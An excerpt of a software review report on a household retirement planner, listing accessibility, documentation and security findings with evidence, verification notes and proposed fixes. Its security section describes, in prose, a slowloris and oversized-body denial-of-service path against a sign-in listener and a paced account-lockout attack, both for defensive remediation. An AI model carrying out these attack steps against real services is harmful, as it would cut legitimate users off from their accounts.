- **Verifier's assessment:** The code behaviour is confirmed. In src/ytd_tracking.py:560-574, incremental mode adds each appended row's hash to existing_hashes, so a later identical row in the same file is skipped. Replace mode (558-560) keeps every incoming row. The Monarch merge comment (ytd_tracking.py:701-704) explicitly treats identical id-less rows as possibly separate purchases. The frontend (line 612) offers 'Add without replacing'. Mitigations and counterpoints the finding understates: (1) the preview (import_preview.py:127-139) applies the same within-file collapse, and its rows_skipped = incoming - would_add shows the collapsed rows in the skipped count, so the loss shows up as a count, though it is labelled only as 'duplicate candidate' and not explained. (2) The product also has a 'Remove Duplicates' action that treats content-identical rows as duplicates, so collapsing identical content is arguably intended policy in the CSV path, and the Monarch merge is the more conservative exception, not proof of a defect. Whether this is a bug or an intentional dedup policy depends on intent that no document I opened settles. I keep it as a low-severity inconsistency at medium confidence. The recommended option (check only against hashes stored before the import) has the double-counting risk the finding itself notes for overlapping uploads into years not yet loaded.
- **Linked implementation items:** W0-05, W4-04

### R1214-UX-07 — Build and update overlays announce elapsed time every second through polite live regions

- **Expert:** usability_accessibility · **Category:** accessibility (screen reader) · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `frontend/index.html:22` — #buildOverlay — The whole overlay card is role="status" aria-live="polite"
  - `frontend/js/dashboard_decomp_build_lifecycle.js:10-14, 24` — refreshBuildOverlayTimer — setInterval(1000) rewrites #buildOverlayDetail to "Elapsed m:ss" inside that region
  - `financial_trends_reporter/frontend/index.html:464, 975-984` — #updateOverlay tick — Same pattern: role=status aria-live=polite, with detail.textContent updated every second
- **Observed behavior:** While a workbook build or Financial Insight update runs (often minutes), the elapsed-time text inside a live region changes every second.
- **Impact:** Screen readers may queue or repeat elapsed-time announcements throughout the run and drown out other speech. How much depends on the screen reader, and it was not checked at runtime.
- **Affected workflows:** Build workbook; Financial Insight Update
- **Root cause:** The live region wraps the whole card, not just meaningful status changes.
- **Options:**
  1. Make only the title/state line live, and mark the elapsed timer aria-live="off" (the progressbar's aria-valuenow already conveys progress)
  2. Announce progress at coarse steps (for example every 25% or every minute) through the shared #rpLive region
- **Recommendation:** Option 1, plus the start, end and error states announced through #rpLive and #rpAlert.
- **Dependencies:** none
- **Implementation considerations:** Keep the visible timer unchanged.
- **Risk of change:** Low.
- **Verification method:** Manual check with NVDA and VoiceOver during a build, plus a static test that the timer element is outside every live region.
- **Verifier's assessment:** #buildOverlay (frontend/index.html:22) has role=status and aria-live=polite on the whole card. refreshBuildOverlayTimer (build_lifecycle.js:10-14) rewrites #buildOverlayDetail every second (setInterval at line 24). Financial Insight's #updateOverlay (index.html:464) uses the same live-region pattern, and its tick (972-984) updates detail.textContent every second. The actual announcement behaviour depends on the screen reader and was not tested at runtime, as the finding itself says. Low severity and medium confidence fit.
- **Linked implementation items:** W3-04

### R1214-UX-08 — User-facing messages give developer instructions that do not apply to the user's setup

- **Expert:** usability_accessibility · **Category:** error messages / terminology · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `frontend/js/dashboard_decomp_row_model.js:477-482` — api — Throws "Application is not available. Start with tools/launchers/start_ui.bat or python tools/launchers/START_UI.py." Callers show it through showMessage, including in remote mode, where the user cannot start anything
  - `launchers/START_APP.bat:1-4` — START_APP — The user's launcher is launchers/START_APP.bat (tools\launchers\START_DESKTOP.py), not the start_ui.bat named in the message
  - `documentation/OPERATIONS_RUNBOOK.md:1131` — launcher table — Documents START_APP.bat as the way to open the planner
  - `src/server/admin_routes.py:37-46` — _HAND_OFF_PAGE — The hand-off page tells the user to run "python -m admin_app"
- **Observed behavior:** When the planner loses its server, or the Admin app is not running, the text names developer scripts and command lines, some of them not the documented launchers.
- **Impact:** A non-technical user, or a remote user who has no access to the server, gets instructions they cannot follow.
- **Affected workflows:** Desktop start-up failure; Remote worker unavailable; Opening system configuration
- **Root cause:** Messages were written for developers and not reviewed per mode.
- **Options:**
  1. Use mode-aware text: desktop "Close and reopen Retirement Planner from its desktop icon"; remote "The server is not answering. Try again in a minute or contact your administrator."
  2. Keep the technical detail but move it into showMessage's technicalDetail option
- **Recommendation:** Both: plain primary text plus technical detail.
- **Dependencies:** Documentation: launcher names
- **Implementation considerations:** window.RetirementRemote.enabled is available for the mode check.
- **Risk of change:** Low.
- **Verification method:** Unit test on the api() not-ready message in both modes, and a copy review.
- **Verifier's assessment:** api() (dashboard_decomp_row_model.js:477-482) throws 'Application is not available. Start with tools/launchers/start_ui.bat or python tools/launchers/START_UI.py.', with no mode check. launchers/START_APP.bat uses tools\launchers\START_DESKTOP.py, and OPERATIONS_RUNBOOK.md:1131 documents START_APP.bat as the way to open the planner. The scripts named in the message do exist under tools/launchers/, but they are developer entry points. _HAND_OFF_PAGE (admin_routes.py:37-46) tells users to run 'python -m admin_app'. This is a copy and terminology issue, and low severity is right.
- **Linked implementation items:** W3-06

### R1214-UX-09 — Text-size and auto-load preferences are silently refused in remote mode (no CSRF token), so they never follow the user

- **Expert:** usability_accessibility · **Category:** remote usability / accessibility settings · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `frontend/js/text_size.js:20-30, 41-47` — setTextSize, init — POST /api/prefs is sent with a raw fetch, no X-CSRF-Token, and .catch(() => {})
  - `frontend/js/dashboard_decomp_checklist_closeout.js:364-374` — setAutoLoad — Same raw POST with no CSRF header
  - `src/gateway/app.py:312-314` — CSRF gate — The gateway refuses every unsafe method that lacks a matching X-CSRF-Token before forwarding
  - `src/server/base_routes.py:123-137` — /api/prefs — Declared REMOTE_OK, so the intent is that it works remotely
- **Observed behavior:** In remote mode, a chosen text size is kept only in that browser's localStorage. The server-side preference is never written, and there is no message. On another device or browser the user starts at 100% again.
- **Impact:** Low-vision users must reset text size on every device. The accessibility setting appears saved but is not.
- **Affected workflows:** Remote planner on several devices; Text-size preference
- **Root cause:** These two calls bypass RetirementApiClient, which adds the CSRF header.
- **Options:**
  1. Route both calls through window.RetirementApiClient.request (or api())
  2. Add the X-CSRF-Token header from window.csrfToken, as saveHoldings does
- **Recommendation:** Option 1, so these calls go through the shared request path.
- **Dependencies:** none
- **Implementation considerations:** RetirementApiClient also triggers the attention refresh on non-GET requests. That is harmless here, but it is one extra GET.
- **Risk of change:** Low.
- **Verification method:** Gateway e2e: change text size, reload in a new browser context as the same user, and expect the size to be kept.
- **Verifier's assessment:** setTextSize (text_size.js:20-30) and setAutoLoad (checklist_closeout.js:364-374) POST /api/prefs with a raw fetch, no X-CSRF-Token header, and a catch that swallows errors. remote_mode.js wrapFetch does not add CSRF, and the only other fetch override, in pywebview_bridge.js, is desktop-only. The gateway (gateway/app.py:312-314) refuses unsafe methods without a matching token before forwarding. /api/prefs POST is REMOTE_OK (base_routes.py:133). In remote mode the server write therefore always fails silently. One unchecked point: I did not verify whether the worker's WORKSPACE_ROOT is per user, which is what 'follows the user across devices' depends on. The silent refusal itself is confirmed.
- **Linked implementation items:** W2-10

### R1214-UX-10 — Landmark and menu semantics gaps across the planner and Financial Insight

- **Expert:** usability_accessibility · **Category:** accessibility (semantics) · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `frontend/index.html:19-21` — main / #sideNav — The step navigation is an <aside> (complementary), not <nav>, and sits inside <main> together with the help aside, so screen readers find no navigation landmark
  - `financial_trends_reporter/frontend/index.html:412-468` — body markup — No <main> landmark and no skip link before the toolbar and cards
  - `financial_trends_reporter/frontend/index.html:415, 1149-1173` — More menu — role="menu" and role="menuitem" without arrow-key handling. Escape closes the menu but does not return focus to the More button
- **Observed behavior:** Assistive-technology users cannot jump to navigation in the planner or to main content in Financial Insight. The landscape-phone More menu claims menu semantics it does not implement.
- **Impact:** Slower navigation for screen-reader users, and an ARIA pattern mismatch that some screen readers handle badly.
- **Affected workflows:** Planner navigation; Financial Insight on a landscape phone
- **Root cause:** Landmarks were added piecemeal, and menu ARIA was applied to a simple list of buttons.
- **Options:**
  1. Use <nav aria-label="Guided steps"> for the steps and move it outside <main>. Add <main> and a skip link to Financial Insight. Drop role=menu and use a disclosure (button with aria-expanded and a list of buttons), returning focus on Escape
  2. Keep role=menu and implement the full APG menu keyboard model
- **Recommendation:** Option 1 (simpler and robust).
- **Dependencies:** none
- **Implementation considerations:** Planner CSS grid layout depends on main's children. Wrapping elements needs a layout check at 1440, 1181 and 375 px.
- **Risk of change:** Low to medium (layout).
- **Verification method:** Landmark assertions in the existing e2e keyboard spec (wi021-keyboard-and-navigation.spec.js) and in Financial Insight gateway specs.
- **Verifier's assessment:** frontend/index.html:17-21 puts #sideNav in an <aside> inside <main>, and grep found no <nav> or role=navigation in frontend/index.html. The planner does have a skip link to #mainPane (line 13), so only the missing navigation landmark applies there. financial_trends_reporter/frontend/index.html has no <main> or skip link (grep). The More menu (415, 1149-1173) uses role=menu and menuitem with no arrow-key handling, and Escape closes it without returning focus to moreBtn. Low severity is right.
- **Linked implementation items:** W3-05

### R1214-UX-11 — Remote opener keeps a saved server address that the user cannot correct from the launcher

- **Expert:** usability_accessibility · **Category:** remote usability / launchers · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `launchers/open_remote.ps1:51-61` — origin resolution — A saved local_state\remote_origin.txt is always used before prompting. A well-formed but wrong address (a typo in the host) is reused forever, and an invalid one throws with no hint to delete the file
  - `launchers/OPEN_REMOTE_USER.bat:1-5` — OPEN_REMOTE_USER — Passes only -Role, so there is no way to reset or re-enter the address from the shortcut
- **Observed behavior:** After one mistyped answer, the Remote User or Admin shortcut opens a page that cannot be reached every time. The only fix is to find and delete a file under local_state.
- **Impact:** A non-technical user stays stuck until someone edits the file.
- **Affected workflows:** Remote launchers (PR #556, #586)
- **Root cause:** The saved answer has no reset path or validation by reachability.
- **GitHub context:** PR #586 (contextual_only); PR #556 (contextual_only)
- **Options:**
  1. Add a -Reset switch and a 'Change server address' shortcut, and include the file path and reset hint in the error text
  2. Before saving a typed answer, check it answers on /login, and re-prompt if not
- **Recommendation:** Option 1. It is minimal and predictable.
- **Dependencies:** none
- **Implementation considerations:** Keep the https-only rule.
- **Risk of change:** Low.
- **Verification method:** Pester or manual: a saved bad origin, then the reset prompt appears and saves a new value.
- **Verifier's assessment:** open_remote.ps1:51-61 prefers the saved local_state\remote_origin.txt over prompting, and OPEN_REMOTE_USER.bat passes only -Role, so a well-formed but wrong saved host keeps being reused with no reset path. That part is confirmed. Overstated: a typed answer is checked by ConvertTo-Origin before it is saved (lines 57-61), so an invalid answer is never saved. The 'invalid one throws with no hint' case only arises when the file was edited by hand. Even then, the error text does not name the file. Low severity.
- **Linked implementation items:** W2-09

### R1214-DOC-05 — Follow-ups that merged PRs deferred are not recorded in the backlog or the security register

- **Expert:** documentation · **Category:** tracked-work-accuracy · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `financial_trends_reporter/access_routes.py:513-522` — passkey_register_options — The current-password check returns 400 on failure, before any challenge is issued, and no attempt is counted or limited. This matches the deferral stated in PR #590 ('Set-up password check has no attempt limit').
  - `documentation/SECURITY_MODEL.md:3, 71-76, 168-176` — Last verified 2026-11-30; passkey paragraph; open questions — The passkey content was added in e9322374 on 2026-12-11 without bumping 'Last verified'. The deferred set-up check limit is not in the register or the open questions.
  - `documentation/reference/BACKLOG.md:22-41` — backlog table — Has no rows for the PR #590 deferrals, for PR #595's unflagged rejected broker-file imports and untested remote mode, or for the duplicated L1-L5 texts from PR #578.
  - `src/attention.py:87-122, 125-130` — _import_items / PROVIDERS — The import provider covers only Monarch balances, transactions and the feed. DESIGN.md:1321-1322 says 'failed or stalled imports' without that limit.
  - `src/draw_forecast.py:20-29` — LIMITATION_TEXT — Comment confirms the page keeps a second copy of the same text (the PR #578 duplication).
- **Observed behavior:** Merged PR descriptions name deferred items: passkey set-up attempt limits, rejected broker imports not flagged, remote mode untested, duplicated limitation text. The repository has no open issues and BACKLOG.md has no rows for them, so they exist only in GitHub PR bodies.
- **Impact:** Deferred security and functional gaps can be forgotten. The authoritative security register looks more complete than it is.
- **Affected workflows:** backlog triage; security register upkeep; remote usage
- **Root cause:** BACKLOG's inflow rule only reads Status lines in future/ documents. Nothing captures deferrals written in PR descriptions.
- **GitHub context:** PR #590 (confirmed); PR #595 (confirmed)
- **Options:**
  1. Add the specific rows now, add the set-up check to SECURITY_MODEL's open items, and bump Last verified.
  2. Also add a PR-template checklist line: 'Deferred items added to BACKLOG.md or SECURITY_MODEL.md'.
- **Recommendation:** Option 1 now, and option 2 so the next PR does not repeat it. Also narrow DESIGN.md's 'failed or stalled imports' to 'failed or stalled Monarch imports'.
- **Dependencies:** none
- **Implementation considerations:** Only PRs #590, #595, #578 and #562 were checked for stated deferrals. Earlier PRs may have more.
- **Risk of change:** Low.
- **Verification method:** Grep BACKLOG.md and SECURITY_MODEL.md for passkey set-up and broker-import rows after the change.
- **Verifier's assessment:** I read the merged PR bodies myself. PR #590 says 'Deferred minors: failed passkey attempts are not rate limited; the set-up password check has no attempt limit'. PR #595 'Not done' says 'Rejected broker file imports are not flagged' and 'Remote (multi-user) mode not tested'. The code matches. In access_routes.py:513-525 (passkey_register_options), store.check_current_password returns 400 before _challenge (the only limiter) runs. store.py:428-430 (check_current_password) counts no failures. attention.py:87-130 (_import_items) covers only Monarch balances, transactions and the feed. BACKLOG.md has no passkey or broker-import rows (its only broker hits, lines 27 and 41, are unrelated). SECURITY_MODEL.md:3 still says 'Last verified 2026-11-30', its passkey paragraph (71-76) does not mention the deferred limits, and its open questions (170-176) omit them. Low severity is right: exploiting the set-up check needs a fully signed-in session. PRs #578 and #562 were not reopened, so the duplicated-text part rests only on the draw_forecast.py:21 comment.
- **Linked implementation items:** W1-11, W1-12, W4-06

### R1214-DOC-07 — CONTRIBUTING cites two test files that no longer exist

- **Expert:** documentation · **Category:** documentation-accuracy · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `documentation/CONTRIBUTING.md:302` — Writing tests - Fixtures — Names tests/fixtures/golden_master_engine_cases.json. git ls-files has no such file; the live fixture is tests/fixtures/synthetic_golden_master_cases.json.
  - `tests/synthetic_plans.py:1-12` — module docstring — Calls golden_master_engine_cases.json the retired original library.
  - `documentation/CONTRIBUTING.md:299, 408-410` — panel-JS-as-text examples — Cites tests/test_zip_screen_panel_functional.py, which was deleted in 072163eb on 2026-12-01 (W4-04).
- **Observed behavior:** The test-writing guidance that CLAUDE.md requires assistants to read points to fixtures and tests that are gone.
- **Impact:** Contributors and assistants look for the wrong golden fixture and an example that no longer exists.
- **Affected workflows:** writing tests; golden-master upkeep
- **Root cause:** Files were retired without a grep of the living documents.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Replace the fixture name with synthetic_golden_master_cases.json, and replace or remove the zip_screen example.
- **Dependencies:** none
- **Implementation considerations:** Check whether the path-citation docs test covers tests/ paths. If it does not, extend it.
- **Risk of change:** Low.
- **Verification method:** Check every backticked tests/ path in CONTRIBUTING.md against git ls-files.
- **Verifier's assessment:** CONTRIBUTING.md:302 names tests/fixtures/golden_master_engine_cases.json. git ls-files lists only tests/fixtures/synthetic_golden_master_cases.json, and tests/synthetic_plans.py:1-12 calls the old file the 'original' library that was replaced. CONTRIBUTING.md:299 and 408-410 cite tests/test_zip_screen_panel_functional.py, which is not in git ls-files. Commit 072163eb ('W4-04: ... ZIP-radius controls run in the sandbox') is consistent with its removal, but I did not confirm the deletion diff itself.
- **Linked implementation items:** W1-11

### R1214-DOC-08 — The generated route and feature references cover only the planner, though their titles imply the whole system

- **Expert:** documentation · **Category:** discoverability · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `documentation/reference/API_ROUTES.md:1-11` — header — Titled 'API routes' and generated from src/server/route_manifest.py only. It does not cover Financial Insight (5057/5058), the Admin app or gateway routes.
  - `financial_trends_reporter/access_routes.py:48-49, 63-64, 89-90` — route sets incl. passkey routes — FI has its own remote-facing routes and guest/owner classifications, including the passkey routes, with no generated reference.
  - `documentation/reference/FEATURE_CATALOG.md:1-10` — header — Built from the planner nav STEPS only, so no Financial Insight features appear.
  - `documentation/DESIGN.md:1417` — Part C — /api/live-snapshot appears only in passing. Part C has no FI contract section.
- **Observed behavior:** A reader looking for what the remote FI listener exposes, or for its guest rules, finds no reference. The only sources are code and runbook prose.
- **Impact:** Remote usage and Financial Insight, both in scope, are harder to audit and harder to keep consistent.
- **Affected workflows:** remote usage review; FI maintenance
- **Root cause:** The generator was built around the planner's route registry. FI and the gateway do not use that registry.
- **Options:**
  1. Rename the references to 'Planner API routes' and 'Planner feature catalog' and say where FI, Admin and gateway routes live. Small effort.
  2. Extend generate_api_routes.py to list FI and gateway routes from their route sets with owner/guest classes. Moderate effort, and prevents drift.
- **Recommendation:** Option 1 now. Option 2 when FI routes next change.
- **Dependencies:** none
- **Implementation considerations:** FI classifications live in OWNER_ONLY_POST, GUEST_WRITABLE_POST and PUBLIC_REMOTE in access_routes.py.
- **Risk of change:** Low.
- **Verification method:** Generator --check passes, and the header states its scope.
- **Verifier's assessment:** The facts hold. API_ROUTES.md:1-11 is generated only from src/server/route_manifest.py and route_registry.py, and FEATURE_CATALOG.md:1-10 only from the planner's nav STEPS. Financial Insight has its own route classes in access_routes.py, and nothing generated covers them. The framing goes too far, though. Both headers name their planner-only sources in the first lines, so the titles do not really imply the whole system. FI's guest and owner route rules are also partly documented in prose at OPERATIONS_RUNBOOK.md:257-259. This is a modest discoverability nit, so I confirmed it only in part and lowered confidence.
- **Linked implementation items:** W4-08

### R1214-DOC-09 — README privacy section says Monarch import calls only api.monarch.com, but the extractor drives the Monarch web app

- **Expert:** documentation · **Category:** documentation-accuracy · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `README.md:189, 222` — Privacy; folder table — 'Monarch Money import ... makes authenticated calls to api.monarch.com only'. The folder table lists Monarch Extractor/ as the scheduled job that refreshes Monarch data.
  - `Monarch Extractor/monarch_extract.py:29` — MONARCH_URL — Set to https://app.monarchmoney.com (browser automation).
  - `Monarch Extractor/monarch_balances.py:27, 152` — ACCOUNTS_URL — https://app.monarch.com/accounts, opened with page.goto.
  - `src/monarch_connector.py:48-51` — ISSUER / MCP_URL — Only the connector path uses api.monarch.com.
- **Observed behavior:** The privacy claim covers the connector only. The scheduled extractor loads Monarch's web app in a browser, along with whatever that app loads.
- **Impact:** The household's 'what leaves the computer' statement is incomplete for the default Monarch path.
- **Affected workflows:** Monarch import; privacy disclosure
- **Root cause:** The text was written for the connector and not widened for the extractor.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Say that the extractor signs in to the Monarch website (app.monarch.com / app.monarchmoney.com) in a browser, and that the optional connector calls api.monarch.com.
- **Dependencies:** none
- **Implementation considerations:** Which third-party hosts the Monarch web app itself loads was not established and should not be claimed.
- **Risk of change:** Low.
- **Verification method:** Grep the tracked extractor files for URLs after the edit.
- **Verifier's assessment:** README.md:189 says Monarch import 'makes authenticated calls to `api.monarch.com` only'. README.md:222 lists Monarch Extractor/ as the scheduled refresh job. That extractor uses MONARCH_URL = https://app.monarchmoney.com (monarch_extract.py:29) and ACCOUNTS_URL = https://app.monarch.com/accounts (monarch_balances.py:27). Only src/monarch_connector.py:49-51 uses api.monarch.com. The 'only' claim is therefore wrong for the extractor path, and confidence rises to high. I did not open the page.goto call at line 152, but the URL constants are enough.
- **Linked implementation items:** W1-10

### R1214-DOC-10 — The household README mixes in operator and developer commands

- **Expert:** documentation · **Category:** clarity · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `README.md:3-5` — Audience — 'the household using the planner and its companion apps'.
  - `README.md:53, 92-94, 161, 172, 193-201, 203-212` — command lines — Includes 'python financial_trends_reporter/main.py', 'python -m admin_app create-admin', 'launchers/register_trends_report_task.ps1', Python versions, PyInstaller and pip/pytest/ruff, alongside household guidance.
  - `README.md:59-77` — multi-user server — Uses Tailscale Funnel, tailnet URLs, Windows accounts and 'python -m src.gateway.ops' in household text.
- **Observed behavior:** Household instructions are interleaved with commands meant for the operator and developers, although the runbook and CONTRIBUTING exist for those readers.
- **Impact:** Higher reading load for a 60-year-old non-expert, and household readers are pointed at commands they should not run.
- **Affected workflows:** onboarding a household member
- **Root cause:** The README predates the audience split into runbook and CONTRIBUTING (W1-02, W1-05).
- **Options:**
  1. Move command lines to the runbook or CONTRIBUTING and leave one-line pointers. Moderate effort.
  2. Keep the content and group it under a clearly labelled 'For the person who runs the install' heading. Small effort.
- **Recommendation:** Option 2 now. Then check whether the in-app Concepts Guide covers what remains.
- **Dependencies:** R1214-DOC-01; R1214-DOC-03
- **Implementation considerations:** Do this together with DOC-01 and DOC-03, which edit the same sections.
- **Risk of change:** Low.
- **Verification method:** Review by a non-technical reader. Grep the README for 'python ' outside the labelled section.
- **Verifier's assessment:** Operator and developer commands do sit inside household sections. README.md:53 and :55 give python invocations in the apps table, :92-94 has `python -m admin_app create-admin`, and :70-73 (the gateway bullet) has `python -m src.gateway.ops`. Two points cut against the finding. README already has a labelled 'For developers' section (around 203-212). Whether the mix actually hurts household readers is an editorial judgement, not something a check can show. So the content is confirmed and the impact is subjective.
- **Linked implementation items:** W1-10

### R1214-DOC-11 — The Draw Forecast L1 limitation notice is wrong when a plan opts out of lot growth

- **Expert:** documentation · **Category:** documentation-accuracy · **Severity:** low · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/draw_forecast.py:20-24` — LIMITATION_TEXT['L1'] — Fixed text says all holdings 'are assumed to appreciate alike'. No lot_growth branch was found (grep of draw_forecast.py and draw_forecast_payload.py).
  - `documentation/FINANCIAL_METHODS.md:906-908` — 7.6 L1 — With lot_growth set to flat, 'lots stay at today's price and gains are understated'.
  - `documentation/reference/release_notes/2026-12-lot-growth-index.md:20-21` — Keeping the old behaviour — Documents the 'Withdrawal Policy,,lot_growth = flat' opt-out.
- **Observed behavior:** On a plan with lot_growth=flat, the page and workbook notice describes appreciating lots. The financial methods document says the opposite for that setting.
- **Impact:** Wrong caveat text for a rare opt-out, and the notice understates the bias toward low gains.
- **Affected workflows:** Draw Forecast page and workbook sheet
- **Root cause:** The notice text was fixed at merge time and does not depend on the setting.
- **GitHub context:** PR #578 (confirmed)
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Choose the L1 text by the lot_growth setting, in both copies (src/draw_forecast.py and dashboard_decomp_draw_forecast.js), or consolidate to one source.
- **Dependencies:** R1214-DOC-05
- **Implementation considerations:** Hand the code change to the financial planner and quality reviewers. Duplicate text exists in the JS.
- **Risk of change:** Low.
- **Verification method:** Build a plan with lot_growth=flat and read the Draw Forecast notice. Runtime was not exercised in this review.
- **Verifier's assessment:** src/draw_forecast.py:20-24 (LIMITATION_TEXT['L1']) is fixed text saying all holdings 'are assumed to appreciate alike'. A grep for lot_growth in src/draw_forecast.py, src/draw_forecast_payload.py and frontend/js/dashboard_decomp_draw_forecast.js finds nothing, so the text never depends on the setting. FINANCIAL_METHODS.md:906-908 says that with lot_growth=flat, lots stay at today's price and gains are understated. The release note documents that opt-out at line 21. For a flat plan the notice is therefore wrong. Confidence stays medium because this static review did not render the page. Jurisdiction and rule year do not apply (this is a modelling caveat, not a tax rule).
- **Linked implementation items:** W4-06

### Security pass findings (R1214-SEC)

These findings come from the focused security pass run after the panel, on remote access and on all imports and exports. It started from this review's system map and findings, prioritised the areas section 12 lists as not inspected, and sent every finding through its own adversarial verifier. Each finding names the attacker and preconditions. They use the same severity scale as the panel findings above; none is critical or high.

### R1214-SEC-01 — Financial Insight's internet-facing listener (5058) has no read timeout, no connection cap and reads up to 64 MiB of body before any sign-in check

- **Expert:** security (security pass) · **Category:** availability / pre-auth resource exhaustion · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `financial_trends_reporter/main.py:582-590` — The remote listener (5058, the Funnel target) is a plain LocalHTTPServer run on a daemon thread, in the same process as the owner's local listener 5057.
  - `src/http_runtime/server.py:12-31, 72-81` — _Handler sets no socket timeout and reads rfile.read(length) for the whole declared body before the app (and so the sign-in gate) runs. ThreadingHTTPServer starts one thread per connection with no cap.
  - `src/http_runtime/host_guard.py:13, 72-73` — The only limit is MAX_REQUEST_BODY_BYTES = 64 MiB per request.
  - `src/gateway/server.py:50-56, 59-127, 129-161` — For contrast: the gateway fixed this for itself (P7-O3). It has a 60 s socket timeout, a total request deadline (_DeadlineReader), a header-only preflight before any body is read, a 32 KiB pre-auth body limit and a 256-connection semaphore. None of this is used by FI's 5058 listener.
  - `financial_trends_reporter/access_routes.py:170-171, 271-281` — POST /api/signin is public, so a body sent there is read and JSON-parsed before any session or throttle check.
- **Threat scenario:** Attacker: an internet stranger. Precondition: they know the Funnel hostname, which is public because ts.net names appear in certificate transparency logs. Steps: (1) open many TLS connections to https://&lt;node>.ts.net (443 goes to 5058) and send POST /api/signin with Content-Length near 64 MiB, either dribbling the body (slowloris) or sending it in full; (2) every connection gets a thread with no timeout, and every complete body is buffered in memory and parsed; (3) repeat until threads or memory run out.
- **Impact:** Financial Insight stops answering for remote family members and also for the owner's local 5057 listener, because both share one process. Memory pressure on the owner's PC or server can affect other apps on that host. No data is exposed.
- **Proposed fix:** Run 5058 on the gateway's hardened server class: _GatewayHTTPServer/_GatewayHandler, or a shared base with a per-read and total deadline, a connection semaphore and a header-only preflight. Cap pre-auth bodies at a few KiB (only /api/signin and the passkey routes are public). Keep 64 MiB nowhere on this listener, because FI guests are view-only and never upload. Add a functional test that a slow or oversized pre-auth body is cut off.
- **Verifier's assessment:** Opened financial_trends_reporter/main.py:570-600. The remote listener is LocalHTTPServer(('127.0.0.1', remote_port), ListenerApp(app,'remote')) on a daemon thread, in the same process as 5057 (lines 582-590). Default --remote-port is 5058 (main.py:550, help text 'Loopback port Tailscale Funnel points at'). src/http_runtime/server.py:12-31: _Handler has no timeout attribute and no setup override. It checks only body_too_large and then does self.rfile.read(length) before app.handle_http, so the FI sign-in gate runs after the whole body has been buffered. server.py:72-81: LocalHTTPServer is ThreadingHTTPServer with daemon_threads and request_queue_size=256, which is a listen backlog, not a connection cap. host_guard.py:14 and 73-74 set MAX_REQUEST_BODY_BYTES = 64 MiB; the finding's line 13 is off by one. For contrast, gateway/server.py:50-127 has CLIENT_SOCKET_TIMEOUT=60, _DeadlineReader, a header-only preflight before the body is read, and a BoundedSemaphore of 256 in _GatewayHTTPServer. gateway/app.py:75 caps gateway-read bodies at 32 KiB. access_routes.py:170-171 returns early for PUBLIC_REMOTE, and /api/signin (271-273) calls request.get_json on the body. This is not a duplicate: R1214-ARC-03 covers SO_REUSEADDR/port squatting, not timeouts or caps. Two things I could not check: whether tailscaled's Funnel reverse proxy adds its own body or slow-client limits, and how many connections it keeps open to the backend. Funnel streams bodies through, so slow dribbling very likely reaches 5058, but that is inferred, not shown. The impact is availability only, so medium is right for a pre-auth, internet-reachable path on the owner's machine.
- **Recommendation (after verification):** As proposed. Serve 5058 with the gateway's hardened server and handler, or a shared base class that has per-read and total deadlines, a connection semaphore and a header-only preflight. Cap pre-auth bodies on 5058 at a few KiB (signin and passkey JSON) and keep a small cap for signed-in guest bodies, because FI guests never upload. Add a functional test for a slow and an oversized pre-auth body. Correction: the cap is at host_guard.py:14, not :13.
- **Linked implementation items:** W2-11

### R1214-SEC-02 — Financial Insight sign-in lockout is account-wide and its throttle is global, so a stranger can block every remote password sign-in; the security model says per-source locking limits this, but the identity store has none

- **Expert:** security (security pass) · **Category:** authentication / lockout denial of service / documentation accuracy · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Relation to panel findings:** new
- **Evidence:**
  - `src/identity/store.py:590-632` — verify_login takes no source address. Five failures (access_core.failure_outcome, max 5) lock the username for 15 minutes for everyone, and a locked account's correct password is refused (612-614).
  - `src/identity/store.py:30-32, 144, 602-603, 629, 634-638` — One process-wide FailureThrottle (20 free failures per 10 min, then up to 60 s). Unknown usernames record into it too.
  - `financial_trends_reporter/access_routes.py:271-289` — /api/signin refuses everyone with 429 while now - last_failure_at &lt; global_delay, before checking the username.
  - `src/access_core.py:59-98` — failure_outcome and FailureThrottle. The delay is 2^(failures-20) capped at 60 s. Requests refused by the throttle are not counted, so an attacker sending about one failure per 16 to 32 s keeps the delay active.
  - `documentation/SECURITY_MODEL.md:104, 119` — SEC-05 (per-source lock) was implemented in the gateway store only. The X-8 residual for the identity store / FI says 'An attacker can still lock a known username (per-source locking from wave 1 limits this)', which is not true for FI.
  - `src/gateway/store.py:652-738` — For contrast: the gateway counts per (user, source) in login_sources and exempts known-good sources from the account-wide lock.
- **Threat scenario:** Attacker: an internet stranger reaching 5058 through Funnel. Precondition: none for the global throttle. Locking a specific person out needs that person's username, and usernames are often first names. Steps: send 5 wrong passwords for the username every 15 minutes, and/or keep about 25 failures (any usernames) in each 10-minute window by sending one failure whenever the delay lapses.
- **Impact:** Family members, and the owner when away from home, cannot sign in to Financial Insight with a password for as long as the attacker keeps going. They see 'Incorrect username or password' or 'Too many attempts'. Passkey sign-in is not affected because it bypasses both checks. No data is exposed. The security register overstates the control.
- **Proposed fix:** Port the gateway's SEC-05 design to the identity store: key failures on (user, forwarded client IP), exempt known-good sources from the account-wide lock, and make the global throttle per source with a detection-only surge counter. Correct SECURITY_MODEL.md X-8 now so it says FI locks per account.
